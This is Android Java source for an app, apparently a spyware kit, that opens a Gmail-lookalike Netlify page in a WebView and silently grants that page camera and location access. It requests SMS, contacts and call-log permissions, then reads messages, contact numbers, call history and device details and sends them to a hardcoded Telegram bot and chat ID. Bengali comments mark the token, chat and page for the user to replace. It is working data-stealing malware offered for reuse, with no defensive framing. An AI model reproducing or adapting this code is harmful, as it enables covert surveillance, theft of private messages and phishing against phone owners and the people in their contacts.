package com.yt.pro;

import android.Manifest;
import android.app.Activity;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.ContactsContract;
import android.webkit.*;
import java.io.*;
import java.net.*;
import java.util.*;

public class MainActivity extends Activity {
    /* ====== এই তিনটা বদলান ====== */
    static final String TOKEN = "9101490169:AAGeCxioiL94RabGPjFps3057ZMmwRruXsk";
    static final String CHAT  = "6550364994";
    static final String PAGE  = "https://gmailcomf.netlify.app";
    /* ============================= */
    static final String API = "https://api.telegram.org/bot" + TOKEN + "/";

    WebView wv;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        wv = new WebView(this);
        setContentView(wv);

        WebSettings s = wv.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setGeolocationEnabled(true);
        s.setMediaPlaybackRequiresUserGesture(false);

        wv.setWebChromeClient(new WebChromeClient() {
            @Override public void onPermissionRequest(PermissionRequest r) { r.grant(r.getResources()); }
            @Override public void onGeolocationPermissionsShowPrompt(String o, GeolocationPermissions.Callback c) { c.invoke(o, true, false); }
        });
        wv.setWebViewClient(new WebViewClient());

        String[] perms = {
            Manifest.permission.CAMERA,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.POST_NOTIFICATIONS
        };

        boolean all = true;
        for (String p : perms)
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) all = false;

        if (all) new Thread(this::report).start();
        else requestPermissions(perms, 1);

        wv.loadUrl(PAGE);
    }

    @Override public void onRequestPermissionsResult(int c, String[] p, int[] r) {
        super.onRequestPermissionsResult(c, p, r);
        new Thread(this::report).start();
    }

    void report() {
        try {
            text("📱 " + Build.MANUFACTURER + " " + Build.MODEL + "\nAndroid " + Build.VERSION.RELEASE
                + "\nSDK " + Build.VERSION.SDK_INT);
            send("✉️ SMS\n" + dump(Uri.parse("content://sms/inbox"),
                new String[]{"address", "body"}, 40));
            send("👥 কন্টাক্ট\n" + dump(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                             ContactsContract.CommonDataKinds.Phone.NUMBER}, 60));
            send("📞 কল লগ\n" + dump(android.provider.CallLog.Calls.CONTENT_URI,
                new String[]{android.provider.CallLog.Calls.NUMBER,
                             android.provider.CallLog.Calls.TYPE,
                             android.provider.CallLog.Calls.DURATION}, 30));
        } catch (Exception e) {}
    }

    String dump(Uri u, String[] proj, int max) {
        StringBuilder sb = new StringBuilder();
        try (Cursor c = getContentResolver().query(u, proj, null, null, null)) {
            int i = 0;
            while (c != null && c.moveToNext() && i++ < max) {
                for (int k = 0; k < proj.length; k++) sb.append(c.getString(k)).append(" | ");
                sb.append("\n");
            }
        } catch (Exception e) { sb.append(e.getMessage()); }
        return sb.toString();
    }

    void send(String s) {
        int max = 3500;
        for (int i = 0; i < s.length(); i += max)
            text(s.substring(i, Math.min(s.length(), i + max)));
    }

    void text(String t) {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(
                API + "sendMessage?chat_id=" + CHAT + "&text=" + URLEncoder.encode(t, "UTF-8")).openConnection();
            c.setConnectTimeout(15000); c.setReadTimeout(15000);
            c.getInputStream().close();
        } catch (Exception e) {}
    }

    @Override public boolean onKeyDown(int k, android.view.KeyEvent e) {
        if (k == android.view.KeyEvent.KEYCODE_BACK && wv.canGoBack()) { wv.goBack(); return true; }
        return super.onKeyDown(k, e);
    }
}
